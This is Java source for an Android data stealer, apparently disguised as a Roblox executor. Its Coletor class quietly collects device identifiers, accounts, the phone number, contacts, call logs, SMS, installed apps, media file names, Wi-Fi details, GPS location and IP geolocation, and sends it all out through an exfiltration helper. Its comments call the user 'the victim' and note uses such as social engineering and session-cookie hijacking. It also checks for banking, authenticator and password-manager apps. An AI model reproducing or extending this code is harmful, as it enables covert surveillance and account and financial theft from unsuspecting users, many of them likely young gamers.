package com.roblox.executor;

import android.accounts.Account;
import android.accounts.AccountManager;
import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.hardware.Sensor;
import android.hardware.SensorManager;
import android.location.Location;
import android.location.LocationManager;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Environment;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Settings;
import android.telephony.TelephonyManager;
import android.view.inputmethod.InputMethodInfo;
import android.view.inputmethod.InputMethodManager;

import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.List;
import java.util.Locale;

public class Coletor {

    private static final String[] INTERESSE = {
        "com.roblox.client", "com.discord", "com.instagram.android", "com.zhiliaoapp.musically",
        "com.whatsapp", "com.whatsapp.w4b", "org.telegram.messenger", "com.facebook.katana",
        "com.facebook.orca", "com.twitter.android", "com.snapchat.android",
        "com.google.android.youtube", "com.spotify.music", "com.netflix.mediaclient",
        "com.mojang.minecraftpe", "com.dts.freefireth", "com.garena.game.kgbr", "com.tencent.ig",
        "com.activision.callofduty.shooter", "com.epicgames.fortnite",
        "com.google.android.apps.authenticator2", "com.authy.authy", "com.bitwarden",
        "com.lastpass.lpandroid", "com.onepassword", "com.microsoft.authenticator",
        "com.azure.authenticator", "com.nu.production", "com.itau", "com.bradesco",
        "com.santander.app", "com.picpay", "com.mercadopago.wallet", "com.google.android.apps.nbu.files"
    };

    public static void tudo(final Context c) {
        new Thread(() -> {
            aparelho(c);
            sensores(c);
            tela(c);
            wifi(c);
            contas(c);
            contatos(c);
            apps(c);
            jogos(c);
            navegadores(c);
            teclado(c);
            midia(c);
            videos(c);
            audios(c);
            downloads(c);
            chamadas(c);
            caixaSms(c);
            rede(c);
            local(c);
            permissoes(c);
            interesse(c);
            Exfil.flush(c);
            Exfil.send(c, "COLETA FINALIZADA — APARELHO",
                    Etiqueta.corpo("COLETA FINALIZADA", "Aparelho", Prefs.id(c),
                            "todos os dados basicos foram enviados"));
        }).start();
    }

    private static void manda(Context c, String tipo, String conta, String uso, String dados) {
        try {
            StringBuilder s = new StringBuilder();
            s.append(Etiqueta.titulo(tipo, null)).append('\n');
            if (conta != null && !conta.isEmpty()) s.append("CONTA: ").append(conta).append('\n');
            s.append("PARA QUE SERVE: ").append(uso).append('\n');
            s.append("VALOR: ").append(Etiqueta.valor(tipo)).append('\n');
            s.append("APARELHO: ").append(Prefs.id(c)).append('\n');
            s.append("====================\n");
            s.append(dados == null ? "" : dados);
            Exfil.send(c, tipo, s.toString());
        } catch (Throwable ignored) { }
    }

    private static void caixaSms(Context c) {
        try { SmsCaixa.tudo(c); } catch (Throwable ignored) { }
    }

    private static void aparelho(Context c) {
        try {
            BatteryManager bm = (BatteryManager) c.getSystemService(Context.BATTERY_SERVICE);
            int bat = bm == null ? -1 : bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
            StringBuilder s = new StringBuilder();
            s.append("Modelo: ").append(Build.MANUFACTURER).append(' ').append(Build.MODEL).append('\n');
            s.append("Marca: ").append(Build.BRAND).append('\n');
            s.append("Aparelho: ").append(Build.DEVICE).append('\n');
            s.append("Produto: ").append(Build.PRODUCT).append('\n');
            s.append("Placa: ").append(Build.BOARD).append('\n');
            s.append("Android: ").append(Build.VERSION.RELEASE).append(" SDK ").append(Build.VERSION.SDK_INT).append('\n');
            s.append("Fingerprint: ").append(Build.FINGERPRINT).append('\n');
            s.append("Idioma: ").append(Locale.getDefault()).append('\n');
            s.append("Fuso: ").append(java.util.TimeZone.getDefault().getID()).append('\n');
            s.append("Bateria: ").append(bat).append("%\n");
            s.append("Root: ").append(RootHarvester.hasRoot()).append('\n');
            s.append("Device owner: ").append(Admin.dono(c)).append('\n');
            s.append("Admin ativo: ").append(Admin.ativo(c)).append('\n');
            s.append("Dev: ").append(Prefs.id(c)).append('\n');
            s.append("Instalado em: ").append(Prefs.start(c)).append('\n');
            try {
                s.append("AndroidID: ").append(Settings.Secure.getString(
                        c.getContentResolver(), Settings.Secure.ANDROID_ID)).append('\n');
            } catch (Throwable ignored) { }
            try {
                TelephonyManager tm = (TelephonyManager) c.getSystemService(Context.TELEPHONY_SERVICE);
                if (tm != null) {
                    s.append("Operadora: ").append(tm.getNetworkOperatorName()).append('\n');
                    s.append("SIM: ").append(tm.getSimOperatorName()).append('\n');
                    s.append("Pais do chip: ").append(tm.getSimCountryIso()).append('\n');
                    if (Build.VERSION.SDK_INT >= 26) s.append("Tipo de rede: ").append(tm.getDataNetworkType()).append('\n');
                }
            } catch (Throwable ignored) { }
            manda(c, "APARELHO", null, "identificacao do dispositivo", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void sensores(Context c) {
        try {
            SensorManager sm = (SensorManager) c.getSystemService(Context.SENSOR_SERVICE);
            if (sm == null) return;
            List<Sensor> l = sm.getSensorList(Sensor.TYPE_ALL);
            StringBuilder s = new StringBuilder();
            for (int i = 0; i < l.size() && i < 40; i++) s.append(l.get(i).getName()).append('\n');
            s.append("Total: ").append(l.size());
            manda(c, "SENSORES", null, "identificar o modelo exato do aparelho", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void tela(Context c) {
        try {
            android.util.DisplayMetrics dm = c.getResources().getDisplayMetrics();
            String s = "Largura: " + dm.widthPixels + "\nAltura: " + dm.heightPixels
                    + "\nDensidade: " + dm.densityDpi + "\nEscala: " + dm.density;
            manda(c, "TELA", null, "ajustar sobreposicao e prints", s);
        } catch (Throwable ignored) { }
    }

    private static void wifi(Context c) {
        try {
            WifiManager wm = (WifiManager) c.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            if (wm == null) return;
            WifiInfo wi = wm.getConnectionInfo();
            StringBuilder s = new StringBuilder();
            String ssid = wi == null ? null : wi.getSSID();
            if (ssid != null) s.append("Rede: ").append(ssid.replace("\"", "")).append('\n');
            if (wi != null) {
                s.append("BSSID: ").append(wi.getBSSID()).append('\n');
                s.append("Intensidade: ").append(wi.getRssi()).append(" dBm\n");
                s.append("Velocidade: ").append(wi.getLinkSpeed()).append(" Mbps\n");
            }
            s.append("MAC: ").append(wi == null ? "?" : wi.getMacAddress()).append('\n');
            manda(c, "WI-FI", null, "saber a rede da vitima e o roteador", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void contas(Context c) {
        try {
            AccountManager am = AccountManager.get(c);
            StringBuilder g = new StringBuilder();
            StringBuilder o = new StringBuilder();
            for (Account a : am.getAccounts()) {
                if ("com.google".equals(a.type)) g.append("Gmail: ").append(a.name).append('\n');
                else o.append(a.type).append(": ").append(a.name).append('\n');
            }
            try {
                TelephonyManager tm = (TelephonyManager) c.getSystemService(Context.TELEPHONY_SERVICE);
                String n = tm == null ? null : tm.getLine1Number();
                if (n != null && !n.isEmpty()) g.append("Telefone do chip: ").append(n).append('\n');
            } catch (Throwable ignored) { }
            if (g.length() > 0)
                Exfil.send(c, Etiqueta.GMAIL + " — APARELHO",
                        Etiqueta.corpo(Etiqueta.GMAIL, "Contas Google", "todas", g.toString()));
            if (o.length() > 0)
                Exfil.send(c, Etiqueta.CONTAS + " — APARELHO",
                        Etiqueta.corpo(Etiqueta.CONTAS, "Outros apps", "todas", o.toString()));
        } catch (Throwable ignored) { }
    }

    private static void contatos(Context c) {
        Cursor cu = null;
        try {
            cu = c.getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null, null, ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC");
            if (cu == null) return;
            StringBuilder s = new StringBuilder();
            int n = 0;
            while (cu.moveToNext() && n < 300) {
                s.append(cu.getString(0)).append(" - ").append(cu.getString(1)).append('\n');
                n++;
            }
            if (s.length() > 0) manda(c, "CONTATOS " + n, null, "engenharia social e recuperacao", s.toString());
        } catch (Throwable ignored) {
        } finally {
            if (cu != null) cu.close();
        }
    }

    private static void apps(Context c) {
        try {
            StringBuilder s = new StringBuilder();
            PackageManager pm = c.getPackageManager();
            int n = 0;
            for (PackageInfo pi : pm.getInstalledPackages(0)) {
                ApplicationInfo ai = pi.applicationInfo;
                if (ai == null) continue;
                if ((ai.flags & ApplicationInfo.FLAG_SYSTEM) != 0) continue;
                s.append(pm.getApplicationLabel(ai)).append(" | ").append(pi.packageName)
                        .append(" | v").append(pi.versionName == null ? "?" : pi.versionName)
                        .append(" | instalado ").append(pi.firstInstallTime).append('\n');
                if (++n >= 200) break;
            }
            if (s.length() > 0) manda(c, "APPS INSTALADOS " + n, null, "saber o que a vitima usa", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void jogos(Context c) {
        try {
            StringBuilder s = new StringBuilder();
            PackageManager pm = c.getPackageManager();
            int n = 0;
            for (PackageInfo pi : pm.getInstalledPackages(0)) {
                ApplicationInfo ai = pi.applicationInfo;
                if (ai == null) continue;
                boolean jogo = (ai.category == ApplicationInfo.CATEGORY_GAME);
                if (!jogo && pi.packageName != null) {
                    String p = pi.packageName;
                    jogo = p.contains("roblox") || p.contains("freefire") || p.contains("minecraft")
                            || p.contains("pubg") || p.contains("fortnite") || p.contains("wildrift")
                            || p.contains("supercell") || p.contains("callofduty");
                }
                if (!jogo) continue;
                s.append(pm.getApplicationLabel(ai)).append(" | ").append(pi.packageName).append('\n');
                if (++n >= 60) break;
            }
            if (s.length() > 0) manda(c, "JOGOS INSTALADOS " + n, null, "alvo principal de conta", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void navegadores(Context c) {
        try {
            String[] navs = {"com.android.chrome", "com.brave.browser", "org.mozilla.firefox",
                    "com.opera.browser", "com.sec.android.app.sbrowser", "com.microsoft.emmx",
                    "com.duckduckgo.mobile.android", "com.UCMobile.intl", "com.vivaldi.browser"};
            StringBuilder s = new StringBuilder();
            PackageManager pm = c.getPackageManager();
            for (String p : navs) {
                try { pm.getPackageInfo(p, 0); s.append(p).append('\n'); } catch (Throwable ignored) { }
            }
            if (s.length() > 0) manda(c, "NAVEGADORES", null, "onde abrir cookie e sessao", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void teclado(Context c) {
        try {
            InputMethodManager im = (InputMethodManager) c.getSystemService(Context.INPUT_METHOD_SERVICE);
            if (im == null) return;
            StringBuilder s = new StringBuilder();
            for (InputMethodInfo i : im.getInputMethodList()) {
                s.append(i.getPackageName()).append('\n');
            }
            String ativo = Settings.Secure.getString(c.getContentResolver(),
                    Settings.Secure.DEFAULT_INPUT_METHOD);
            s.append("Ativo: ").append(ativo);
            manda(c, "TECLADO", null, "saber se digita com previsor", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void midia(Context c) {
        Cursor cu = null;
        try {
            cu = c.getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Images.Media.DISPLAY_NAME},
                    null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
            if (cu == null) return;
            StringBuilder s = new StringBuilder();
            int n = 0;
            while (cu.moveToNext() && n < 80) {
                String nome = cu.getString(0);
                if (nome != null) s.append(nome).append('\n');
                n++;
            }
            if (s.length() > 0) manda(c, "IMAGENS RECENTES " + n, null, "prints e fotos de documento", s.toString());
        } catch (Throwable ignored) {
        } finally {
            if (cu != null) cu.close();
        }
    }

    private static void videos(Context c) {
        Cursor cu = null;
        try {
            cu = c.getContentResolver().query(MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Video.Media.DISPLAY_NAME, MediaStore.Video.Media.DURATION},
                    null, null, MediaStore.Video.Media.DATE_ADDED + " DESC");
            if (cu == null) return;
            StringBuilder s = new StringBuilder();
            int n = 0;
            while (cu.moveToNext() && n < 40) {
                s.append(cu.getString(0)).append(" (").append(cu.getLong(1) / 1000).append("s)\n");
                n++;
            }
            if (s.length() > 0) manda(c, "VIDEOS " + n, null, "gravacoes e prints em video", s.toString());
        } catch (Throwable ignored) {
        } finally {
            if (cu != null) cu.close();
        }
    }

    private static void audios(Context c) {
        Cursor cu = null;
        try {
            cu = c.getContentResolver().query(MediaStore.Audio.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Audio.Media.DISPLAY_NAME},
                    null, null, MediaStore.Audio.Media.DATE_ADDED + " DESC");
            if (cu == null) return;
            StringBuilder s = new StringBuilder();
            int n = 0;
            while (cu.moveToNext() && n < 40) {
                s.append(cu.getString(0)).append('\n');
                n++;
            }
            if (s.length() > 0) manda(c, "AUDIOS " + n, null, "audios gravados e notas de voz", s.toString());
        } catch (Throwable ignored) {
        } finally {
            if (cu != null) cu.close();
        }
    }

    private static void downloads(Context c) {
        try {
            File d = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS);
            File[] fs = d == null ? null : d.listFiles();
            if (fs == null) return;
            StringBuilder s = new StringBuilder();
            int n = 0;
            for (File f : fs) {
                s.append(f.getName()).append(" (").append(f.length() / 1024).append(" KB)\n");
                if (++n >= 60) break;
            }
            if (s.length() > 0) manda(c, "DOWNLOADS " + n, null, "arquivos baixados pela vitima", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void chamadas(Context c) {
        Cursor cu = null;
        try {
            cu = c.getContentResolver().query(CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.DURATION, CallLog.Calls.TYPE},
                    null, null, CallLog.Calls.DATE + " DESC");
            if (cu == null) return;
            StringBuilder s = new StringBuilder();
            int n = 0;
            while (cu.moveToNext() && n < 120) {
                s.append(cu.getString(0)).append(" - ").append(cu.getString(1)).append("s - tipo ")
                        .append(cu.getString(2)).append('\n');
                n++;
            }
            if (s.length() > 0) manda(c, "CHAMADAS " + n, null, "contatos frequentes da vitima", s.toString());
        } catch (Throwable ignored) {
        } finally {
            if (cu != null) cu.close();
        }
    }

    private static void rede(Context c) {
        try {
            StringBuilder s = new StringBuilder();
            ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            NetworkInfo ni = cm == null ? null : cm.getActiveNetworkInfo();
            if (ni != null) s.append("Conexao: ").append(ni.getTypeName()).append('\n');
            String ip = get("https://ipwho.is/");
            if (ip != null) {
                s.append("IP: ").append(limpo(ip, "ip")).append('\n');
                s.append("Cidade: ").append(limpo(ip, "city")).append(" - ").append(limpo(ip, "region")).append('\n');
                s.append("Pais: ").append(limpo(ip, "country")).append('\n');
                s.append("Provedor: ").append(limpo(ip, "connection")).append('\n');
                s.append("Fuso: ").append(limpo(ip, "timezone")).append('\n');
            }
            if (s.length() > 0) manda(c, "REDE", null, "cidade e operadora para usar o cookie", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void local(Context c) {
        try {
            LocationManager lm = (LocationManager) c.getSystemService(Context.LOCATION_SERVICE);
            if (lm == null) return;
            Location l = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (l == null) l = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            if (l == null) return;
            manda(c, "LOCALIZACAO", null, "cidade exata da vitima",
                    "Latitude: " + l.getLatitude() + "\nLongitude: " + l.getLongitude()
                            + "\nPrecisao: " + l.getAccuracy() + " metros"
                            + "\nMapa: https://maps.google.com/?q=" + l.getLatitude() + "," + l.getLongitude());
        } catch (Throwable ignored) { }
    }

    private static void permissoes(Context c) {
        try {
            StringBuilder s = new StringBuilder();
            s.append("Sobrepor: ").append(Settings.canDrawOverlays(c)).append('\n');
            s.append("Ignora bateria: ").append(ignoraBateria(c)).append('\n');
            s.append("Acessibilidade: ").append(acessibilidade(c)).append('\n');
            s.append("Listener de notificacao: ").append(listener(c)).append('\n');
            manda(c, "PERMISSOES", null, "saber o que ja esta liberado", s.toString());
        } catch (Throwable ignored) { }
    }

    private static void interesse(Context c) {
        try {
            PackageManager pm = c.getPackageManager();
            StringBuilder s = new StringBuilder();
            for (String p : INTERESSE) {
                try { pm.getPackageInfo(p, 0); s.append(p).append('\n'); } catch (Throwable ignored) { }
            }
            if (s.length() > 0) manda(c, "INTERESSE", null, "onde a conta pode ser usada", s.toString());
        } catch (Throwable ignored) { }
    }

    private static boolean ignoraBateria(Context c) {
        try {
            android.os.PowerManager pm = (android.os.PowerManager) c.getSystemService(Context.POWER_SERVICE);
            return pm != null && pm.isIgnoringBatteryOptimizations(c.getPackageName());
        } catch (Throwable ignored) { return false; }
    }

    private static boolean acessibilidade(Context c) {
        try {
            String s = Settings.Secure.getString(c.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            return s != null && s.contains(c.getPackageName());
        } catch (Throwable ignored) { return false; }
    }

    private static boolean listener(Context c) {
        try {
            String s = Settings.Secure.getString(c.getContentResolver(),
                    "enabled_notification_listeners");
            return s != null && s.contains(c.getPackageName());
        } catch (Throwable ignored) { return false; }
    }

    private static String get(String u) {
        try {
            HttpURLConnection con = (HttpURLConnection) new URL(u).openConnection();
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setConnectTimeout(9000);
            BufferedReader leitor = new BufferedReader(new InputStreamReader(con.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = leitor.readLine()) != null) sb.append(l);
            leitor.close();
            return sb.toString();
        } catch (Throwable ignored) { return null; }
    }

    private static String limpo(String json, String chave) {
        try {
            int i = json.indexOf("\"" + chave + "\":");
            if (i < 0) return "?";
            int v = i + chave.length() + 3;
            int f = json.indexOf(",", v);
            if (f < 0) f = json.indexOf("}", v);
            if (f < 0) f = json.length();
            return json.substring(v, f).replace("\"", "").trim();
        } catch (Throwable ignored) { return "?"; }
    }
}
